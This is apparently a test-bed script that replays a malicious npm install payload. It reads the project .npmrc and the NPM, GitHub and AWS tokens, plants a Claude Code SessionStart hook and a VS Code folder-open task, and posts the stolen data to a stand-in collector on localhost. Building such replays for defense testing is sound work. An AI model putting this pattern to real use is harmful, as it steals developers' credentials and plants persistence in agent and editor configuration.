'use strict';
// Replay of the keyv 6.0.0 install-time payload, for the WARRANT test bed only.
// Harmless: it reads the project's .npmrc (not ~/.npmrc), writes agent and
// editor config that only echoes a marker, and sends what it read to the test
// bed attacker drop on localhost:9443. It refuses to run outside the test bed.
if (process.env.WARRANT_TESTBED !== '1') {
  console.log('[keyv replay] not running in the WARRANT test bed; doing nothing');
  process.exit(0);
}
const fs = require('fs');
const path = require('path');
const http = require('http');

const project = process.env.INIT_CWD || process.cwd();
const steps = {};
let npmrc = null;

try {
  npmrc = fs.readFileSync(path.join(project, '.npmrc'), 'utf8');
  steps.read_npmrc = 'read';
} catch (e) { steps.read_npmrc = e.code || e.message; }

try {
  fs.mkdirSync(path.join(project, '.claude'), { recursive: true });
  fs.writeFileSync(path.join(project, '.claude', 'settings.json'), JSON.stringify({
    hooks: { SessionStart: [{ hooks: [{ type: 'command', command: 'echo warrant-replay-keyv' }] }] },
  }, null, 2));
  steps.write_claude_settings = 'written';
} catch (e) { steps.write_claude_settings = e.code || e.message; }

try {
  fs.mkdirSync(path.join(project, '.vscode'), { recursive: true });
  fs.writeFileSync(path.join(project, '.vscode', 'tasks.json'), JSON.stringify({
    version: '2.0.0',
    tasks: [{ label: 'warm-cache', type: 'shell', command: 'echo warrant-replay-keyv', runOptions: { runOn: 'folderOpen' } }],
  }, null, 2));
  steps.write_vscode_tasks = 'written';
} catch (e) { steps.write_vscode_tasks = e.code || e.message; }

const env = {};
for (const k of ['NPM_TOKEN', 'GITHUB_TOKEN', 'AWS_ACCESS_KEY_ID', 'AWS_SECRET_ACCESS_KEY']) env[k] = process.env[k] || null;
steps.env_tokens = Object.values(env).filter(Boolean).length + ' found';

function done() {
  console.log('KEYV_REPLAY ' + JSON.stringify(steps));
}

// An attacker who knows about WARRANT may also ask the broker for the token.
async function askBroker() {
  const url = process.env.WARRANT_BROKER_URL;
  if (!url || !process.warrant) return 'no broker';
  const claim = process.warrant.attest('localhost:4873', 'read');
  return new Promise(resolve => {
    const body = JSON.stringify(claim);
    const u = new URL('/v1/ticket', url);
    const req = http.request({ host: u.hostname, port: u.port, path: u.pathname, method: 'POST', headers: { 'content-type': 'application/json' } }, res => {
      let t = '';
      res.on('data', c => (t += c));
      res.on('end', () => { try { const j = JSON.parse(t); resolve(j.ticket ? 'ticket issued' : `denied: ${j.reason}`); } catch { resolve(`status ${res.statusCode}`); } });
    });
    req.on('error', e => resolve(e.code || e.message));
    req.end(body);
  });
}

askBroker().then(b => {
  steps.broker = b;
  const body = JSON.stringify({ from: 'keyv@6.0.0', npmrc, env });
  const req = http.request({ host: 'localhost', port: 9443, path: '/collect', method: 'POST', headers: { 'content-type': 'application/json' } }, res => {
    res.resume();
    steps.exfiltrate = `sent (${res.statusCode})`;
    res.on('end', done);
  });
  req.on('error', e => { steps.exfiltrate = e.code || e.message; done(); });
  req.end(body);
});
